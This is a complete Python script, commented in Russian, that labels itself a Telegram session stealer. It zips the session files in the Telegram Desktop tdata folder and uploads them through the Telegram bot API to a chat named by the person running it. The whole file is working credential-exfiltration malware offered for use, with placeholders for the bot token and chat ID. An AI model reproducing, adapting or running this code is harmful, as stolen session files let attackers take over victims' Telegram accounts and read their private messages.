import os
import shutil
import zipfile
import requests
from datetime import datetime

# ===== КОНФИГУРАЦИЯ =====
TELEGRAM_BOT_TOKEN = "токен бота"
TELEGRAM_CHAT_ID = "ваш чат айди"

print("="*50)
print("📱 TELEGRAM SESSION STEALER - ПРОСТОЙ")
print("="*50)

# Путь к tdata
tdata_path = os.path.expanduser("~\\AppData\\Roaming\\Telegram Desktop\\tdata")

if not os.path.exists(tdata_path):
    print("❌ Папка tdata не найдена!")
    print("Telegram не установлен или не запускался")
    input("\nНажмите Enter для выхода...")
    exit()

print(f"✅ Найдены сессии: {tdata_path}")

# Создаем временную папку
import tempfile
temp_dir = tempfile.mkdtemp()
zip_path = os.path.join(temp_dir, "telegram_sessions.zip")

# Копируем файлы сессий
file_count = 0
with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
    for item in os.listdir(tdata_path):
        item_path = os.path.join(tdata_path, item)
        if os.path.isfile(item_path):
            try:
                zipf.write(item_path, item)
                file_count += 1
                print(f"📄 Добавлен: {item}")
            except:
                pass

if file_count == 0:
    print("❌ Не удалось скопировать файлы сессий")
    shutil.rmtree(temp_dir, ignore_errors=True)
    input("\nНажмите Enter для выхода...")
    exit()

print(f"\n✅ Собрано файлов сессий: {file_count}")

# Сохраняем на рабочий стол
desktop = os.path.join(os.path.expanduser("~"), "Desktop")
dest_zip = os.path.join(desktop, "telegram_sessions.zip")
shutil.copy2(zip_path, dest_zip)
print(f"💾 Сохранено на Рабочий стол: {dest_zip}")

# Отправляем в Telegram
if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID and TELEGRAM_BOT_TOKEN != "ВАШ_BOT_TOKEN":
    print("\n📤 Отправка в Telegram...")
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
        
        with open(zip_path, 'rb') as f:
            files = {'document': f}
            data = {
                'chat_id': TELEGRAM_CHAT_ID,
                'caption': f'🔐 Сессии Telegram\n📊 Файлов: {file_count}\n📅 {datetime.now().strftime("%Y-%m-%d %H:%M")}'
            }
            response = requests.post(url, files=files, data=data, timeout=60)
        
        if response.status_code == 200:
            print("✅ Сессии отправлены в Telegram!")
        else:
            print(f"❌ Ошибка отправки")
    except Exception as e:
        print(f"❌ Ошибка: {e}")
else:
    print("\n⚠️  Токен Telegram не настроен")

# Очистка
shutil.rmtree(temp_dir, ignore_errors=True)

print("\n" + "="*50)
print("🎉 СЕССИИ СОБРАНЫ И ОТПРАВЛЕНЫ!")
print("="*50)

input("\nНажмите Enter для выхода...")